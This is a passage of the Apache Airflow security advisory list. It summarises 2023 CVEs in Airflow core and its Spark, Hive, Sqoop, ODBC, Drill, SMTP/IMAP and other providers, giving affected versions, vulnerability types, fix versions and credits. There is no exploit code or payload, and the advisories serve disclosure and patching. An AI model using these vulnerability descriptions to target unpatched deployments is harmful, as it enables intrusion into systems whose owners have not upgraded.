Apache Airflow, versions prior to 2.7.2, contains a security vulnerability that allows authenticated users of Airflow to list warnings for all DAGs, even if the user had no permission to see those DAGs. It would reveal the dag_ids and the stack-traces of import errors for those DAGs with import errors.<br>Users of Apache Airflow are advised to upgrade to version 2.7.2 or newer to mitigate the risk associated with this vulnerability.<br><br>

### References
* https://github.com/apache/airflow/pull/34355
* https://lists.apache.org/thread/h5tvsvov8j55wojt5sojdprs05oby34d


### Credits
* balis0ng (finder)
* Hussein Awala (remediation developer)


## Bypass permission verification to view task instances of other dags ## { #CVE-2023-42663 }

CVE-2023-42663 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-42663) [\[CVE json\]](./CVE-2023-42663.cve.json) [\[OSV json\]](./CVE-2023-42663.osv.json)



_Last updated: 2023-10-14T09:47:24.055Z_

### Affected

* Apache Airflow before 2.7.2


### Description

<p>Apache Airflow, versions before 2.7.2, has a vulnerability that allows an authorized user who has access to read specific DAGs only, to read information about task instances in other DAGs.<br>Users of Apache Airflow are advised to upgrade to version 2.7.2 or newer to mitigate the risk associated with this vulnerability.<br></p>

### References
* https://github.com/apache/airflow/pull/34315
* https://lists.apache.org/thread/xj86cvfkxgd0cyqfmz6mh1bsfc61c6o9


### Credits
* balis0ng (finder)
* Ephraim Anierobi (remediation developer)


## Apache HDFS Provider error message suggested installation of incorrect pip package ## { #CVE-2023-41267 }

CVE-2023-41267 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-41267) [\[CVE json\]](./CVE-2023-41267.cve.json) [\[OSV json\]](./CVE-2023-41267.osv.json)



_Last updated: 2023-09-14T07:46:36.891Z_

### Affected

* Apache Airflow HDFS Provider before 4.1.1


### Description

<span style="background-color: rgb(255, 255, 255);">In the Apache Airflow HDFS Provider, versions prior to 4.1.1, a documentation&nbsp;info pointed users to an install incorrect pip package. As this package name was unclaimed, in theory, an attacker could claim this package and provide code that would be executed when this package was installed. The Airflow team has since taken ownership of the package (neutralizing the risk), and fixed the doc strings in version 4.1.1</span><br>

### References
* https://github.com/apache/airflow/pull/33813
* https://lists.apache.org/thread/ggthr5pn42bn6wcr25hxnykjzh4ntw7z


### Credits
* AnupamAs01 (finder)


## Secrets can be unmasked in the "Rendered Template"  ## { #CVE-2023-40712 }

CVE-2023-40712 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-40712) [\[CVE json\]](./CVE-2023-40712.cve.json) [\[OSV json\]](./CVE-2023-40712.osv.json)



_Last updated: 2023-09-12T11:05:46.999Z_

### Affected

* Apache Airflow before 2.7.1


### Description

Apache Airflow, versions before 2.7.1, is affected by a vulnerability that allows authenticated&nbsp;users who have access to see the task/dag in the UI, to craft a URL, which could lead to unmasking the secret configuration of the task that otherwise would be masked in the UI.<br><br>Users are strongly advised to upgrade to&nbsp;version 2.7.1 or later which has removed the vulnerability.

### References
* https://github.com/apache/airflow/pull/33512
* https://github.com/apache/airflow/pull/33516
* https://lists.apache.org/thread/jw1yv4lt6hpowqbb0x4o3tdp0jhx2bts


### Credits
* klexadoc (finder)


## Apache Airflow Dag Runs Broken Access Control Vulnerability ## { #CVE-2023-40611 }

CVE-2023-40611 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-40611) [\[CVE json\]](./CVE-2023-40611.cve.json) [\[OSV json\]](./CVE-2023-40611.osv.json)



_Last updated: 2023-09-12T11:05:20.884Z_

### Affected

* Apache Airflow before 2.7.1


### Description

Apache Airflow, versions before 2.7.1, is affected by a vulnerability that allows&nbsp;authenticated and DAG-view authorized Users to modify some DAG run detail values when submitting notes. This could have them alter details such as configuration parameters, start date, etc.<br><br>Users should upgrade to version 2.7.1 or later which has removed the vulnerability.<br>

### References
* https://github.com/apache/airflow/pull/33413
* https://lists.apache.org/thread/8y9xk1s3j4qr36yzqn8ogbn9fl7pxrn0


### Credits
* happyhacking (finder)


## Session fixation in Apache Airflow web interface ## { #CVE-2023-40273 }

CVE-2023-40273 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-40273) [\[CVE json\]](./CVE-2023-40273.cve.json) [\[OSV json\]](./CVE-2023-40273.osv.json)



_Last updated: 2023-09-12T06:41:25.454Z_

### Affected

* Apache Airflow before 2.7.0


### Description

<p>The session fixation vulnerability allowed the authenticated user to continue accessing Airflow webserver even after the password of the user has been reset by the admin - up until the expiry of the session of the user. Other than manually cleaning the session database (for <code>database</code>&nbsp;session backend), or changing the secure_key and restarting the webserver, there were no mechanisms to force-logout the user (and all other users with that).</p><p>With this fix implemented, when using the&nbsp;<code>database</code>&nbsp;session backend, the existing sessions of the user are invalidated when the password of the user is reset. When using the <code>securecookie</code>&nbsp;session backend, the sessions are NOT invalidated and still require changing the secure key and restarting the webserver (and logging out all other users), but the user resetting the password is informed about it with a flash message warning displayed in the UI. Documentation is also updated explaining this behaviour.</p>Users of Apache Airflow are advised to upgrade to version 2.7.0 or newer to mitigate the risk associated with this vulnerability.<br>

### References
* https://github.com/apache/airflow/pull/33347
* https://lists.apache.org/thread/9rdmv8ln4y4ncbyrlmjrsj903x4l80nj
* https://www.openwall.com/lists/oss-security/2023/08/23/1


### Credits
* Yusuf AYDIN (@h1_yusuf) (finder)
* L3yx of Syclover Security Team. (finder)
* Son Tran of VNPT-VCI (finder)
* Thuong Nguyen (@nthuong95) (finder)


## Apache Airflow Spark Provider Arbitrary File Read via JDBC ## { #CVE-2023-40272 }

CVE-2023-40272 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-40272) [\[CVE json\]](./CVE-2023-40272.cve.json) [\[OSV json\]](./CVE-2023-40272.osv.json)



_Last updated: 2023-08-17T13:52:26.145Z_

### Affected

* Apache Airflow Spark Provider before 4.1.3


### Description

<p>Apache Airflow Spark Provider, versions before 4.1.3, is affected by a vulnerability that allows an attacker to pass in malicious parameters when establishing a connection giving an opportunity to read files on the Airflow server.<br>It is recommended to upgrade to a version that is not affected.</p><p></p>

### References
* https://lists.apache.org/thread/t03gktyzyor20rh06okd91jtqmw6k1l7


### Credits
* sw0rd1ight (finder)


## Apache Airflow Spark Provider Deserialization Vulnerability RCE ## { #CVE-2023-40195 }

CVE-2023-40195 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-40195) [\[CVE json\]](./CVE-2023-40195.cve.json) [\[OSV json\]](./CVE-2023-40195.osv.json)



_Last updated: 2023-08-28T07:49:59.173Z_

### Affected

* Apache Airflow Spark Provider before 4.1.3


### Description

Deserialization of Untrusted Data, Inclusion of Functionality from Untrusted Control Sphere vulnerability in Apache Software Foundation Apache Airflow Spark Provider.<br><br><br><span style="background-color: rgb(255, 255, 255);">When the Apache Spark provider is installed on an Airflow deployment, an Airflow user that is authorized to configure Spark hooks can effectively run arbitrary code on the Airflow node by pointing it at a malicious Spark server. Prior to version 4.1.3, this was not called out in the documentation explicitly, so it is possible that administrators provided authorizations to configure Spark hooks without taking this into account. We recommend administrators to review their configurations to make sure the authorization to configure Spark hooks is only provided to fully trusted users.<br><br>To view the warning in the docs please visit&nbsp;<a target="_blank" rel="nofollow" href="https://airflow.apache.org/docs/apache-airflow-providers-apache-spark/4.1.3/connections/spark.html">https://airflow.apache.org/docs/apache-airflow-providers-apache-spark/4.1.3/connections/spark.html</a><br><br><br></span>

### References
* https://github.com/apache/airflow/pull/33233
* https://lists.apache.org/thread/fzy95b1d6zv31j5wrx3znhzcscck2o24


### Credits
* happyhacking-k (finder)


## Apache Airflow Drill Provider Arbitrary File Read Vulnerability ## { #CVE-2023-39553 }

CVE-2023-39553 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-39553) [\[CVE json\]](./CVE-2023-39553.cve.json) [\[OSV json\]](./CVE-2023-39553.osv.json)



_Last updated: 2023-08-11T18:42:20.040Z_

### Affected

* Apache Airflow Drill Provider before 2.4.3


### Description

Improper Input Validation vulnerability in Apache Software Foundation Apache Airflow Drill Provider.<br><br><span style="background-color: rgb(255, 255, 255);">Apache Airflow Drill Provider is affected by a vulnerability that allows an attacker to pass in malicious parameters when establishing a connection with DrillHook giving an opportunity to read files on the Airflow server.</span><br><p>This issue affects Apache Airflow Drill Provider: before 2.4.3.<br><span style="background-color: rgb(255, 255, 255);">It is recommended to upgrade to a version that is not affected.</span><br></p>

### References
* https://github.com/apache/airflow/pull/33074
* https://lists.apache.org/thread/ozpl0opmob49rkcz8svo8wkxyw1395sf


### Credits
* sw0rd1ight of Caiji Sec Team and 4ra1n of Chaitin Tech (finder)
* happyhacking (finder)


## Airflow "Run task" feature allows execution with unnecessary priviledges ## { #CVE-2023-39508 }

CVE-2023-39508 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-39508) [\[CVE json\]](./CVE-2023-39508.cve.json) [\[OSV json\]](./CVE-2023-39508.osv.json)



_Last updated: 2023-08-05T06:47:11.955Z_

### Affected

* Apache Airflow before 2.6.0


### Description

Execution with Unnecessary Privileges, : Exposure of Sensitive Information to an Unauthorized Actor vulnerability in Apache Software Foundation Apache Airflow.<p>The "Run Task" feature enables authenticated user to bypass some of the restrictions put in place. It allows to execute code in the webserver context as well as allows to bypas limitation of access the user has to certain DAGs. The "Run Task" feature is considered dangerous and it has been removed entirely in Airflow 2.6.0<br></p><p>This issue affects Apache Airflow: before 2.6.0.</p>

### References
* https://github.com/apache/airflow/pull/29706
* https://lists.apache.org/thread/j2nkjd0zqvtqk85s6ywpx3c35pvzyx15


### Credits
* balis0ng (finder)


## SMTP/IMAP client components allowed MITM due to missing Certificate Validation ## { #CVE-2023-39441 }

CVE-2023-39441 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-39441) [\[CVE json\]](./CVE-2023-39441.cve.json) [\[OSV json\]](./CVE-2023-39441.osv.json)



_Last updated: 2023-08-23T15:39:49.970Z_

### Affected

* Apache Airflow SMTP Provider before 1.30
* Apache Airflow IMAP Provider before 3.3.0
* Apache Airflow before 2.7.0


### Description

<span style="background-color: rgb(255, 255, 255);">Apache Airflow SMTP Provider </span><span style="background-color: rgb(255, 255, 255);">before 1.3.0</span><span style="background-color: rgb(255, 255, 255);">, Apache Airflow IMAP Provider </span><span style="background-color: rgb(255, 255, 255);">before 3.3.0, and</span><span style="background-color: rgb(255, 255, 255);">&nbsp;Apache Airflow </span><span style="background-color: rgb(255, 255, 255);">before 2.7.0 are affected by the&nbsp;</span>Validation of OpenSSL Certificate vulnerability.<br><br><span style="background-color: rgb(255, 255, 255);">The default SSL context with SSL library did not check a server's X.509&nbsp;</span><span style="background-color: rgb(255, 255, 255);">certificate.&nbsp; Instead, the code accepted any certificate, which could&nbsp;</span><span style="background-color: rgb(255, 255, 255);">result in the disclosure of mail server credentials or mail contents&nbsp;</span><span style="background-color: rgb(255, 255, 255);">when the client connects to an attacker in a MITM position.<br><br></span><span style="background-color: var(--wht);">Users are strongly advised to upgrade to Apache Airflow version 2.7.0 or newer, Apache Airflow IMAP Provider version 3.3.0 or newer, and Apache Airflow SMTP Provider version 1.3.0 or newer to mitigate the risk associated with this vulnerability</span>

### References
* https://github.com/apache/airflow/pull/33075
* https://github.com/apache/airflow/pull/33108
* https://github.com/apache/airflow/pull/33070
* https://lists.apache.org/thread/xzp4wgjg2b1o6ylk2595df8bstlbo1lb


### Credits
* Martin Schobert, Pentagrid AG (finder)


## Improper Input Validation in Hive Provider with proxy_user ## { #CVE-2023-37415 }

CVE-2023-37415 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-37415) [\[CVE json\]](./CVE-2023-37415.cve.json) [\[OSV json\]](./CVE-2023-37415.osv.json)



_Last updated: 2023-07-13T07:35:30.726Z_

### Affected

* Apache Airflow Apache Hive Provider before 6.1.2


### Description

Improper Input Validation vulnerability in Apache Software Foundation Apache Airflow Apache Hive Provider.<br><br>Patching on top of CVE-2023-35797<br><p>Before&nbsp;6.1.2<span style="background-color: rgb(255, 255, 255);">&nbsp;the proxy_user option can also inject semicolon.<br></span><br>This issue affects Apache Airflow Apache Hive Provider: before 6.1.2.<br><br></p><p>It is recommended updating provider version to 6.1.2 in order to avoid this vulnerability.</p><p></p>

### References
* https://lists.apache.org/thread/9wx0jlckbnycjh8nj5qfwxo423zvm41k


### Credits
* Son Tran from VNPT - VCI (reporter)


## Exposure of sensitive connection information, DOS and SSRF on "test connection" feature ## { #CVE-2023-37379 }

CVE-2023-37379 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-37379) [\[CVE json\]](./CVE-2023-37379.cve.json) [\[OSV json\]](./CVE-2023-37379.osv.json)



_Last updated: 2023-08-23T15:38:53.691Z_

### Affected

* Apache Airflow before 2.7.0


### Description

<p>Apache Airflow, in versions prior to 2.7.0, contains a security vulnerability that can be exploited by an authenticated user possessing Connection edit privileges. This vulnerability allows the user to access connection information and exploit the test connection feature by sending many requests, leading to a denial of service (DoS) condition on the server. Furthermore, malicious actors can leverage this vulnerability to establish harmful connections with the server.</p><p>Users of Apache Airflow are strongly advised to upgrade to version 2.7.0 or newer to mitigate the risk associated with this vulnerability. Additionally, administrators are encouraged to review and adjust user permissions to restrict access to sensitive functionalities, reducing the attack surface.</p><br>

### References
* https://github.com/apache/airflow/pull/32052
* https://lists.apache.org/thread/g5c9vcn27lr14go48thrjpo6f4vw571r


### Credits
* kuteminh11 (finder)
* khoabda of Zalo Security Team (finder)
* Sayooj B Kumar(Team bi0s & CRED Security team) (finder)
* Son Tran from VNPT - VCI (finder)
* KmhlYXJ0 (finder)


## ReDoS via dags function ## { #CVE-2023-36543 }

CVE-2023-36543 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-36543) [\[CVE json\]](./CVE-2023-36543.cve.json) [\[OSV json\]](./CVE-2023-36543.osv.json)



_Last updated: 2023-07-21T10:49:41.270Z_

### Affected

* Apache Airflow before 2.6.3


### Description

Apache Airflow, versions before 2.6.3, has a vulnerability where an authenticated user can use crafted input to make the current request hang.&nbsp;It is recommended to upgrade to a version that is not affected

### References
* https://github.com/apache/airflow/pull/32060
* https://lists.apache.org/thread/tokfs980504ylgk3cv3hjlnrtbv4tng4


### Credits
* National Cyber Security VietNam (NCS VietNam) (finder)
* hungtd (finder)


## Access to DAGs without relevant permission ## { #CVE-2023-35908 }

CVE-2023-35908 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-35908) [\[CVE json\]](./CVE-2023-35908.cve.json) [\[OSV json\]](./CVE-2023-35908.osv.json)



_Last updated: 2023-07-12T09:14:08.022Z_

### Affected

* Apache Airflow before 2.6.3


### Description

Apache Airflow, versions before 2.6.3, is affected by a vulnerability that allows unauthorized read access to a DAG through the URL.&nbsp;It is recommended to upgrade to a version that is not affected

### References
* https://github.com/apache/airflow/pull/32014
* https://lists.apache.org/thread/vsflptk5dt30vrfggn96nx87d7zr6yvw


### Credits
* Name : Karthikeyan Singaravelan  Employer : Visa (finder)


## Airflow Apache ODBC and MSSQL Providers Arbitrary File Read Vulnerability ## { #CVE-2023-35798 }

CVE-2023-35798 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-35798) [\[CVE json\]](./CVE-2023-35798.cve.json) [\[OSV json\]](./CVE-2023-35798.osv.json)



_Last updated: 2023-06-27T11:39:49.794Z_

### Affected

* Apache Airflow ODBC Provider before 4.0.0
* Apache Airflow MSSQL Provider before 3.4.1


### Description

Input Validation vulnerability in Apache Software Foundation Apache Airflow ODBC Provider, Apache Software Foundation Apache Airflow MSSQL Provider.<p>This&nbsp;vulnerability is considered low since it requires DAG code to use `<span style="background-color: rgb(255, 255, 255);">get_sqlalchemy_connection` and someone with access to connection resources specifically&nbsp;updating the connection to <span style="background-color: rgb(255, 255, 255);">exploit it.</span><br></span><br>This issue affects Apache Airflow ODBC Provider: before 4.0.0; Apache Airflow MSSQL Provider: before 3.4.1.<br><br>It is recommended to&nbsp;<span style="background-color: rgb(255, 255, 255);">upgrade to a version that is not affected</span></p>

### References
* https://github.com/apache/airflow/pull/31984
* https://lists.apache.org/thread/951rb9m7wwox5p30tdvcfjxq8j1mp4pj


### Credits
* id_No2015429 of 3H Secruity Team (finder)


## Apache Airflow Hive Provider Beeline RCE with Principal ## { #CVE-2023-35797 }

CVE-2023-35797 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-35797) [\[CVE json\]](./CVE-2023-35797.cve.json) [\[OSV json\]](./CVE-2023-35797.osv.json)



_Last updated: 2023-07-03T09:08:49.038Z_

### Affected

* Apache Airflow Apache Hive Provider before 6.1.1


### Description

Improper Input Validation vulnerability in Apache Software Foundation Apache Airflow Hive Provider.<br><p>This issue affects Apache Airflow Apache Hive Provider: before 6.1.1.<br><br><span style="background-color: rgb(255, 255, 255);">Before version 6.1.1 it was&nbsp;</span><span style="background-color: rgb(255, 255, 255);">possible to bypass the security check to RCE via</span><br><span style="background-color: rgb(255, 255, 255);">principal parameter. For this to be&nbsp;<span style="background-color: rgb(255, 255, 255);">exploited it requires access to modifying the connection details.</span><br></span><br>It is recommended updating provider version to 6.1.1 in order to avoid this&nbsp;vulnerability.</p>

### References
* https://github.com/apache/airflow/pull/31983
* https://lists.apache.org/thread/30y19ok07fw52x5hnkbhwqo3ho0wwc1y


### Credits
* id_No2015429 of 3H Secruity Team (reporter)


## Information disclosure on configuration view ## { #CVE-2023-35005 }

CVE-2023-35005 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-35005) [\[CVE json\]](./CVE-2023-35005.cve.json) [\[OSV json\]](./CVE-2023-35005.osv.json)



_Last updated: 2023-06-19T08:15:11.464Z_

### Affected

* Apache Airflow from 2.5.0 before 2.6.2


### Description

<div>In Apache Airflow, some potentially sensitive values were being shown to the user in certain situations.</div><div>This vulnerability is mitigated by the fact configuration is not shown in the UI by default (only if `[webserver] expose_config` is set to `non-sensitive-only`), and not all uncensored values are actually sentitive.</div><br><div>This issue affects Apache Airflow: from 2.5.0 before 2.6.2. Users are recommended to update to version 2.6.2 or later.<br></div>

### References
* https://github.com/apache/airflow/pull/31788
* https://github.com/apache/airflow/pull/31820
* https://lists.apache.org/thread/o4f2cxh0054m9tlxpb81c1yhylor5gjd


### Credits
* Piotr Chomiak from Astro product security team (finder)


## Remote code execution vulnerability ## { #CVE-2023-34395 }

CVE-2023-34395 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-34395) [\[CVE json\]](./CVE-2023-34395.cve.json) [\[OSV json\]](./CVE-2023-34395.osv.json)



_Last updated: 2023-06-27T11:36:51.331Z_

### Affected

* Apache Airflow ODBC Provider before 4.0.0


### Description

Improper Neutralization of Argument Delimiters in a Command ('Argument Injection') vulnerability in Apache Software Foundation Apache Airflow ODBC Provider.<br><span style="background-color: rgb(255, 255, 255);">In OdbcHook, A privilege escalation vulnerability exists in a system due to controllable ODBC driver parameters that allow the loading of arbitrary dynamic-link libraries, resulting in command execution.<br></span>Starting version 4.0.0 driver can be set only from the hook constructor.<br><p>This issue affects Apache Airflow ODBC Provider: before 4.0.0.</p>

### References
* https://github.com/apache/airflow/pull/31713
* https://lists.apache.org/thread/l26yykftzbhc9tgcph8cso88bc2lqwwd


### Credits
* KmhlYXJ0 (finder)


## KubernetesPodOperator RCE via connection configuration ## { #CVE-2023-33234 }

CVE-2023-33234 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-33234) [\[CVE json\]](./CVE-2023-33234.cve.json) [\[OSV json\]](./CVE-2023-33234.osv.json)



_Last updated: 2023-05-30T10:56:52.167Z_

### Affected

* Apache Airflow CNCF Kubernetes Provider from 5.0.0 through 6.1.0


### Description

Arbitrary code execution in Apache Airflow CNCF Kubernetes provider version 5.0.0 allows user to change xcom sidecar image and resources via Airflow connection.<br><br>In order to exploit this weakness, a user would already need elevated permissions (Op or Admin) to change the connection object in this manner.&nbsp; Operators should upgrade to provider version 7.0.0 which has removed the vulnerability.<br><br>

### References
* https://lists.apache.org/thread/n1vpgl6h2qsdm52o9m2tx1oo86tl4gnq


## Stored XSS on Apache Airflow ## { #CVE-2023-29247 }

CVE-2023-29247 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-29247) [\[CVE json\]](./CVE-2023-29247.cve.json) [\[OSV json\]](./CVE-2023-29247.osv.json)



_Last updated: 2023-05-08T09:01:33.604Z_

### Affected

* Apache Airflow before 2.6.0


### Description

Task instance details page in the UI is vulnerable to a stored XSS.<p>This issue affects Apache Airflow: before 2.6.0.</p><br>

### References
* https://github.com/apache/airflow/pull/30447
* https://github.com/apache/airflow/pull/30779
* https://lists.apache.org/thread/kqf5lxmko133780clsp827xfsh4xd3fl


### Credits
* taidh from VNPT - VCI (finder)
* kuteminh11 (finder)


## Apache Airflow Spark Provider Arbitrary File Read via JDBC ## { #CVE-2023-28710 }

CVE-2023-28710 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-28710) [\[CVE json\]](./CVE-2023-28710.cve.json) [\[OSV json\]](./CVE-2023-28710.osv.json)



_Last updated: 2023-04-07T14:55:42.112Z_

### Affected

* Apache Airflow Spark Provider before 4.0.1


### Description

Improper Input Validation vulnerability in Apache Software Foundation Apache Airflow Spark Provider.<p>This issue affects Apache Airflow Spark Provider: before 4.0.1.</p>

### References
* https://github.com/apache/airflow/pull/30223
* https://lists.apache.org/thread/lb9w9114ow00h2nkn8bjm106v5x1p1d2


### Credits
* Xie Jianming of  Nsfocus (finder)


## Airflow Apache Drill Provider Arbitrary File Read Vulnerability ## { #CVE-2023-28707 }

CVE-2023-28707 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-28707) [\[CVE json\]](./CVE-2023-28707.cve.json) [\[OSV json\]](./CVE-2023-28707.osv.json)



_Last updated: 2023-04-07T14:53:21.428Z_

### Affected

* Apache Airflow Drill Provider before 2.3.2


### Description

Improper Input Validation vulnerability in Apache Software Foundation Apache Airflow Drill Provider.<p>This issue affects Apache Airflow Drill Provider: before 2.3.2.</p>

### References
* https://github.com/apache/airflow/pull/30215
* https://lists.apache.org/thread/dfoj7q1nd0vhhsl8fjg63z4j6mfmdxtk


### Credits
* Kai Zhao of 3H Secruity Team (finder)


## Apache Airflow Hive Provider Beeline Remote Command Execution ## { #CVE-2023-28706 }

CVE-2023-28706 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-28706) [\[CVE json\]](./CVE-2023-28706.cve.json) [\[OSV json\]](./CVE-2023-28706.osv.json)



_Last updated: 2023-04-07T14:54:35.049Z_

### Affected

* Apache Airflow Hive Provider before 6.0.0


### Description

Improper Control of Generation of Code ('Code Injection') vulnerability in Apache Software Foundation Apache Airflow Hive Provider.<p>This issue affects Apache Airflow Hive Provider: before 6.0.0.</p>

### References
* https://github.com/apache/airflow/pull/30212
* https://lists.apache.org/thread/dl20xxd51xvlx0zzc0wzgxfjwgtbbxo3


### Credits
* sw0rd1ight of Caiji Sec Team and 4ra1n of Chaitin Tech (finder)


## Airflow Sqoop Provider RCE Vulnerability ## { #CVE-2023-27604 }

CVE-2023-27604 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-27604) [\[CVE json\]](./CVE-2023-27604.cve.json) [\[OSV json\]](./CVE-2023-27604.osv.json)



_Last updated: 2023-08-28T07:47:27.394Z_

### Affected

* Apache Airflow Sqoop Provider before 4.0.0


### Description

Apache Airflow Sqoop Provider, versions before 4.0.0, is affected by a vulnerability that allows an attacker pass parameters with the connections, which makes it possible to implement RCE attacks via ‘sqoop import --connect’, obtain airflow server permissions, etc. T<span style="background-color: rgb(255, 255, 255);">he attacker needs to be logged in and have authorization (permissions) to create/edit connections.<br></span><br> It is recommended to upgrade to a version that is not affected.<br>This issue was reported independently by <span style="background-color: rgb(255, 255, 255);">happyhacking-k</span>, And Xie Jianming and LiuHui of Caiji Sec Team also reported it.

### References
* https://github.com/apache/airflow/pull/33039
* https://lists.apache.org/thread/lswlxf11do51ob7f6xyyg8qp3n7wdrgd


### Credits
* happyhacking-k (finder)
* Xie Jianming of Caiji Sec Team (finder)
* Liu Hui of Caiji Sec Team (finder)


## Arbitrary file read via AWS provider ## { #CVE-2023-25956 }

CVE-2023-25956 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-25956) [\[CVE json\]](./CVE-2023-25956.cve.json) [\[OSV json\]](./CVE-2023-25956.osv.json)



_Last updated: 2023-03-07T08:23:39.736Z_

### Affected

* Apache Airflow AWS Provider before 7.2.1


### Description

Generation of Error Message Containing Sensitive Information vulnerability in the Apache Airflow AWS Provider.<br><br><p>This issue affects Apache Airflow AWS Provider versions before 7.2.1.</p>

### References
* https://github.com/apache/airflow/pull/29587
* https://lists.apache.org/thread/07pl9y4gdpw2c6rzqm77dvkm2z2kb5gv


### Credits
* Son Tran from VNPT - VCI (finder)
* kuteminh11 (finder)


## Privilege escalation using airflow logs ## { #CVE-2023-25754 }

CVE-2023-25754 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-25754) [\[CVE json\]](./CVE-2023-25754.cve.json) [\[OSV json\]](./CVE-2023-25754.osv.json)



_Last updated: 2023-05-08T11:57:41.997Z_

### Affected

* Apache Airflow before 2.6.0


### Description

Privilege Context Switching Error vulnerability in Apache Software Foundation Apache Airflow.<p>This issue affects Apache Airflow: before 2.6.0.</p>

### References
* https://github.com/apache/airflow/pull/29506
* https://lists.apache.org/thread/3y83gr0qb8t49ppfk4fb2yk7md8ltq4v


### Credits
* ksw9722@naver.com (finder)


## Apache Airflow Hive Provider Beeline RCE ## { #CVE-2023-25696 }

CVE-2023-25696 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-25696) [\[CVE json\]](./CVE-2023-25696.cve.json) [\[OSV json\]](./CVE-2023-25696.osv.json)



_Last updated: 2023-02-24T11:48:19.499Z_

### Affected

* Apache Airflow Hive Provider before 5.1.3


### Description

Improper Input Validation vulnerability in the Apache Airflow Hive Provider.<br><br><p>This issue affects Apache Airflow Hive Provider versions before 5.1.3.</p>

### References
* https://github.com/apache/airflow/pull/29502
* https://lists.apache.org/thread/99g0qm56wmgdxmbtdsvhj4rdnxhpzpml


### Credits
* id_No2015429 of 3H Secruity Team (finder)


## Information disclosure in Apache Airflow ## { #CVE-2023-25695 }

CVE-2023-25695 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-25695) [\[CVE json\]](./CVE-2023-25695.cve.json) [\[OSV json\]](./CVE-2023-25695.osv.json)



_Last updated: 2023-03-15T09:37:07.873Z_

### Affected

* Apache Airflow before 2.5.2


### Description

Generation of Error Message Containing Sensitive Information vulnerability in Apache Software Foundation Apache Airflow.<p>This issue affects Apache Airflow: before 2.5.2.</p>

### References
* https://github.com/apache/airflow/pull/29501
* https://lists.apache.org/thread/z8w6ckzs61ql365tv4d19k82o67r15p2


### Credits
* kuteminh11 (finder)


## Sqoop Apache Airflow Provider Remote Code Execution Vulnerability ## { #CVE-2023-25693 }

CVE-2023-25693 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-25693) [\[CVE json\]](./CVE-2023-25693.cve.json) [\[OSV json\]](./CVE-2023-25693.osv.json)



_Last updated: 2023-02-24T11:48:09.839Z_

### Affected

* Apache Airflow Sqoop Provider before 3.1.1


### Description

Improper Input Validation vulnerability in the Apache Airflow Sqoop Provider.<br><br><p>This issue affects Apache Airflow Sqoop Provider versions before 3.1.1.</p>

### References
* https://github.com/apache/airflow/pull/29500
* https://lists.apache.org/thread/79qn8g5xbq036f8crb115obvr22l52q4


### Credits
*  L3yx of Syclover Security Team (finder)


## Google Cloud Sql Provider Denial Of Service ## { #CVE-2023-25692 }

CVE-2023-25692 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-25692) [\[CVE json\]](./CVE-2023-25692.cve.json) [\[OSV json\]](./CVE-2023-25692.osv.json)



_Last updated: 2023-02-24T11:47:58.411Z_

### Affected

* Apache Airflow Google Provider before 8.10.0


### Description

Improper Input Validation vulnerability in the Apache Airflow Google Provider.<br><br><p>This issue affects Apache Airflow Google Provider versions before 8.10.0.</p>

### References
* https://github.com/apache/airflow/pull/29499
* https://lists.apache.org/thread/ks4l78l5rwdpmvfn7y7yhs179nyxtlsh


### Credits
* Xie Jianming of Caiji Sec Team (finder)


## Google Cloud Sql Provider Remote Command Execution ## { #CVE-2023-25691 }

CVE-2023-25691 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-25691) [\[CVE json\]](./CVE-2023-25691.cve.json) [\[OSV json\]](./CVE-2023-25691.osv.json)



_Last updated: 2023-02-24T11:35:47.925Z_

### Affected

* Apache Airflow Google Provider before 8.10.0


### Description

Improper Input Validation vulnerability in the Apache Airflow Google Provider.<br><br><p>This issue affects Apache Airflow Google Provider versions before 8.10.0.</p>

### References
* https://github.com/apache/airflow/pull/29497
* https://lists.apache.org/thread/zdr8ovfttbh7kj0lydgcw88tbt2nmkcy


### Credits
* Xie Jianming of Caiji Sec Team (finder)


## Scheduler remote DoS ## { #CVE-2023-22888 }

CVE-2023-22888 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-22888) [\[CVE json\]](./CVE-2023-22888.cve.json) [\[OSV json\]](./CVE-2023-22888.osv.json)



_Last updated: 2023-07-12T09:17:51.316Z_

### Affected

* Apache Airflow before 2.6.3


### Description

Apache Airflow, versions before 2.6.3, is affected by a vulnerability that allows an attacker to cause a service disruption by manipulating the run_id parameter. This vulnerability is considered low since it requires an authenticated user to exploit it. It is recommended to upgrade to a version that is not affected

### References
* https://github.com/apache/airflow/pull/32293
* https://lists.apache.org/thread/dnlht2hvm7k81k5tgjtsfmk27c76kq7z


### Credits
* Zhipeng Zhang (@timon8) (finder)


## Apache Airflow path traversal by authenticated user ## { #CVE-2023-22887 }

CVE-2023-22887 [\[CVE\]](https://cve.org/CVERecord?id=CVE-2023-22887) [\[CVE json\]](./CVE-2023-22887.cve.json) [\[OSV json\]](./CVE-2023-22887.osv.json)



_Last updated: 2023-07-13T10:31:08.518Z_

### Affected

* Apache Airflow before 2.6.3


